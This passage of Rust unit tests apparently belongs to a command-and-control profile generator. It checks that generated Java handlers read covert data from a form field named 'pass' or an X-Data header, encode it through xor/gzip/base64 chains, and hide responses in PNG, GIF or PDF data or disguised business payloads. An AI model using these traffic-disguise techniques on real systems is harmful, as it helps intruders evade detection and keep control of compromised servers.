            include_str!("../../../assets/profiles/business/biz_json_log_report.yaml"),
            include_str!("../../../assets/profiles/business/biz_login_aes_hex.yaml"),
            include_str!("../../../assets/profiles/business/biz_media_gif.yaml"),
            include_str!("../../../assets/profiles/business/biz_report_pdf.yaml"),
            include_str!("../../../assets/profiles/business/biz_openapi_order_json.yaml"),
            include_str!("../../../assets/profiles/business/biz_workbench_session_json.yaml"),
            include_str!("../../../assets/profiles/business/biz_soap_order_xml.yaml"),
        ] {
            let profile = C2Profile::parse("biz", body).expect("parse business profile");
            let vars =
                build_profile_vars(&profile, "", "", "rk").expect("generate business profile");
            let template = "{{globalCode}}\n{{requestChannel}}\n{{requestDecryptionChain}}\n{{runtimeBootstrap}}\n{{responseEncryptionChain}}\n{{responseChannel}}";
            let rendered = crate::template::render_template(template, &vars);
            assert!(crate::template::find_unresolved_placeholders(&rendered).is_empty());
            assert!(!vars.get("globalCode").unwrap().is_empty());
            assert!(!vars.get("requestChannel").unwrap().is_empty());
        }
    }

    #[test]
    fn stego_response_chains_emit_java_snippets() {
        for (chain, needle) in [
            ("base64->pngidat", "pngIdatChunk("),
            ("base64->gifdata", "gifEncode("),
            ("base64->pdfstream", "pdfEncode("),
        ] {
            let yaml = format!(
                concat!(
                    "name: s\n",
                    "staticVars:\n  xorKey: \"689d8c242be5f6f0\"\n",
                    "requestEncryptionChain: \"xor->gzip->base64->json\"\n",
                    "responseDecryptionChain: \"{}\"\n",
                    "request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n",
                    "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
                ),
                chain
            );
            let profile = C2Profile::parse("s", &yaml).unwrap();
            let vars = build_profile_vars(&profile, "", "", "rk").unwrap();
            let enc = vars.get("responseEncryptionChain").unwrap();
            assert!(
                enc.contains(needle),
                "chain {chain} missing {needle}: {enc}"
            );
            let global = vars.get("globalCode").unwrap();
            assert!(
                global.contains(needle.trim_end_matches('(')),
                "chain {chain} missing method in global code"
            );
        }
    }

    #[test]
    fn profile_vars_respect_channel_and_chain_order() {
        let yaml = concat!(
            "name: p\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: \"xor->gzip->base64->json\"\n",
            "responseDecryptionChain: \"xor->gzip->base64->json\"\n",
            "request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
        );
        let profile = C2Profile::parse("p", yaml).unwrap();
        let vars = build_profile_vars(&profile, "", "", "rk").unwrap();
        let dec = vars.get("requestDecryptionChain").unwrap();
        let json_pos = dec.find("jsonDecode").unwrap();
        let b64_pos = dec.find("base64Decode").unwrap();
        let gz_pos = dec.find("gzipDecode").unwrap();
        let xor_pos = dec.find("xor(").unwrap();
        assert!(json_pos < b64_pos && b64_pos < gz_pos && gz_pos < xor_pos);
        let enc = vars.get("responseEncryptionChain").unwrap();
        let xor_pos = enc.find("xor(").unwrap();
        let gz_pos = enc.find("gzipEncode").unwrap();
        let b64_pos = enc.find("base64Encode").unwrap();
        let json_pos = enc.find("jsonEncode").unwrap();
        assert!(xor_pos < gz_pos && gz_pos < b64_pos && b64_pos < json_pos);
        let global = vars.get("globalCode").unwrap();
        assert!(global.contains("jsonEscape("));
        assert!(!global.contains("stripAppends("));
    }

    #[test]
    fn form_and_header_channels_generate_extraction_code() {
        let form_yaml = concat!(
            "name: f\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: xor->base64\n",
            "responseDecryptionChain: xor\n",
            "request:\n  requestBodyEnum: FormParameters\n",
            "  requestFormParameters:\n    pass: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n"
        );
        let form = C2Profile::parse("f", form_yaml).unwrap();
        let vars = build_profile_vars(&form, "", "", "rk").unwrap();
        assert!(vars
            .get("requestChannel")
            .unwrap()
            .contains("request.getParameter(\"pass\")"));

        let header_yaml = concat!(
            "name: h\n",
            "staticVars:\n  xorKey: \"0123456789abcdef\"\n",
            "requestEncryptionChain: xor->hex\n",
            "responseDecryptionChain: base64\n",
            "request:\n  requestBody: \"fixed\"\n",
            "  requestHeaders:\n    X-Data: \"@@@CHANNEL\"\n",
            "response:\n  responseCode: 200\n  responseHeaders:\n    X-Result: \"@@@CHANNEL\"\n",
            "  responseBody: \"@@@CHANNEL\"\n"
        );
        let header = C2Profile::parse("h", header_yaml).unwrap();
        let vars = build_profile_vars(&header, "", "", "rk").unwrap();
        let req = vars.get("requestChannel").unwrap();
        assert!(req.contains("request.getHeader(\"X-Data\")"));
        let resp = vars.get("responseChannel").unwrap();
        assert!(resp.contains("response.setHeader(\"X-Result\""));
        assert!(!resp.contains("getOutputStream"));
    }
}
